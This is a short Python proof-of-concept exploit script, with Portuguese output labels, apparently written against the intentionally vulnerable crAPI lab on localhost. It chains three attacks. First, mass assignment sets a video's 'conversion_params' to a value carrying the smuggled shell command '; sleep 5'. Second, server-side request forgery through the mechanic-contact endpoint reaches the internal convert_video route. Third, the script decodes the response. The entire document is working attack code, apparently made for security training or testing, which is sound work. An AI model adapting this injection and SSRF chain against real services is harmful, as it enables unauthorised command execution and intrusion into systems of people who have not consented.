import json, io, base64, requests
BASE = "http://127.0.0.1:8888"
r = requests.post(BASE + "/identity/api/auth/login", json={"email": "teste@teste.com", "password": "!123Qwerty"})
tok = r.json()["token"]; H = {"Authorization": "Bearer " + tok}
r = requests.post(BASE + "/identity/api/v2/user/videos", headers=H, files={"file": ("poc.mp4", io.BytesIO(b"not a real video"), "video/mp4")})
print("upload:", r.status_code, r.text[:200])
vid = r.json().get("id")
r = requests.put(BASE + f"/identity/api/v2/user/videos/{vid}", headers=H, json={"videoName": "poc.mp4", "conversion_params": "-v codec h264; sleep 5"})
print("mass assignment conversion_params:", r.status_code, r.text[:200])
r = requests.get(BASE + f"/identity/api/v2/user/videos/convert_video?video_id={vid}", headers=H)
print("chamada direta (bloqueada):", r.status_code, r.text[:200])
body = {"mechanic_code": "TRAC_JHN", "problem_details": "x", "vin": "38P7L684B48030329", "mechanic_api": f"http://crapi-identity:8080/identity/api/v2/user/videos/convert_video?video_id={vid}", "repeat_request_if_failed": False, "number_of_repeats": 1}
r = requests.post(BASE + "/workshop/api/merchant/contact_mechanic", headers=H, json=body)
print("via SSRF:", r.status_code, r.text[:300])
try:
    msg = r.json()["response_from_mechanic_api"]["message"]
    print("mensagem decodificada:", base64.b64decode(msg + "=" * (-len(msg) % 4)).decode(errors="replace"))
except Exception: pass
